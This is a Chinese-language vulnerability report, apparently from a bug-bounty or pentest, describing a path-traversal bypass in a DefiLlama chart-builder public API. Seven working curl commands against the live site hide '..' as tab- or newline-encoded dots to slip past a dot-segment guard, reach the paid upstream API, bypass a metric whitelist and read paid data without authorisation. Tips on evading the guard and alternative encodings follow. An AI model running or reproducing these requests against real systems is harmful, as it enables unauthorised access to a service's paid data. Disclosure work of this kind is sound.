# DefiLlama chart-builder protocol 路径穿越（dot-segment 守卫 %09/%0A 绕过）

## 前置条件
- 无需账号/订阅/Bearer：`/api/public/...` 是公开端点。
- 只需能直连 https://defillama.com 443。
- payload 中 `..` 用 `.%09.`（制表符）或 `.%0A.`（换行）表示——URL 解析时控制字符被剥离，还原成 `..`，从而绕过应用自己写的 dot-segment 检查。

## 入口
```
GET /api/public/pro-dashboard/chart-builder/adapter-metrics/breakdowns/by-chain/{fees|volume|active-users}?protocol=<PAYLOAD>
Host: defillama.com
```

服务端把 `protocol` 直接拼成上游 URL：
```
https://pro-api.llama.fi/<付费API_KEY>/v2/chart/<metric>/protocol/<protocol>/chain-breakdown
```

## 复现（七发，全部 curl --noproxy '*' 直连）

```bash
H=https://defillama.com
P=/api/public/pro-dashboard/chart-builder/adapter-metrics/breakdowns/by-chain

# ① 注入点自证：不带 protocol 也打到内部上游
curl -sS --noproxy '*' "$H$P/fees"
# 500 {"error":"Failed to fetch protocol chain data",
#      "details":"/v2/chart/fees/chain/off_chain: [500] Internal server error"}

# ② 守卫在场：直接 ../ 被拦
curl -sS --noproxy '*' "$H$P/fees?protocol=..%2f..%2f..%2f..%2fprotocols"
# 500 {"details":"Upstream path has a dot segment"}

# ③ 绕过：%09 藏点，路径被解析到根
curl -sS --noproxy '*' "$H$P/fees?protocol=.%09./.%09./.%09./.%09./zqx9probe"
# 500 {"details":"/zqx9probe/chain-breakdown: [404] Route not found"}

# ④ 再上一级：上游首段是被程序脱敏的付费 Key 占位
curl -sS --noproxy '*' "$H$P/fees?protocol=.%09./.%09./.%09./.%09./.%09./zqx9probe"
# {"details":"/[REDACTED]/zqx9probe/chain-breakdown: [404] {\"error\":\"Not found\"}"}

# ⑤ 坐实上游主机（与 ④ 去掉 Key 后逐字一致）
curl -sS --noproxy '*' "https://pro-api.llama.fi/zqx9probe"
# {"error":"API Key is wrong"}

# ⑥ 对照：metric 白名单存在
curl -sS --noproxy '*' "$H$P/tvl?protocol=lido"
# 400 {"error":"Unsupported metric: tvl"}

# ⑦ 绕过白名单 + 数据回显：穿越到 /v2/chart/tvl/protocol/lido/chain-breakdown
curl -sS --noproxy '*' "$H$P/fees?protocol=.%09./.%09./tvl%2fprotocol%2flido"
# HTTP 200, 216955 bytes, application/json
# {"series":[{"name":"Ethereum","data":[[1608418800,1484680],...}],...}

# 同理 active-users → 200 / 1578B
curl -sS --noproxy '*' "$H$P/fees?protocol=.%09./.%09./active-users%2fprotocol%2flido"
```

## 判据
| 观察 | 含义 |
|---|---|
| ① details 含 `/v2/chart/<metric>/...` | protocol 确实被拼进上游路径（注入点存在） |
| ② `Upstream path has a dot segment` | 开发者有守卫，需绕 |
| ③ details 变成 `/<name>/chain-breakdown: [404] Route not found` | 穿越生效，路径已跳出 /v2/chart/<metric>/protocol/ |
| ⑤ 直连 pro-api 的回显与 ④ 去掉 Key 段逐字一致 | 上游主机坐实为 pro-api.llama.fi |
| ⑦ 200 + 数万~数十万字节 series JSON | metric 白名单被绕过、付费上游数据回显给匿名客户端 |

## 失败/常见坑
- 用 `--get --data-urlencode` 会把 `%09` 二次编码，导致 `%2509`，守卫不被绕 → 直接把 payload 拼进 URL。
- 走记录代理常出现 502/TLS EOF 假阴性 → 一律 `--noproxy '*'` 直连。
- ① 若 details 里没有 `/v2/chart/...`，说明端点改了拼接方式，注入点已不存在，收手。
- ③ 若仍回 `Upstream path has a dot segment`，说明守卫已改为「先 decode 再判」，该绕过失效；可再试 `.%0A.`、`%2e%09%2e` 等，但成功率低。

## 影响边界（为什么不更高）
- 主机固定为 pro-api.llama.fi，后缀固定 `/chain-breakdown`，`?`/`#` 被编码 → 无法改 host、无法注入 query，属受限路径穿越 / SSRF-lite。
- Key 段被程序输出时脱敏成 `[REDACTED]`，未泄露实际密钥。
- 输出恒 `application/json`，对 apex 同源 HTML/脚本源无增益（不能升级为脚本注入/会话劫持）。定级 medium（白名单绕过 + 付费数据未授权读取 + 内部路由/Key 位置泄露）。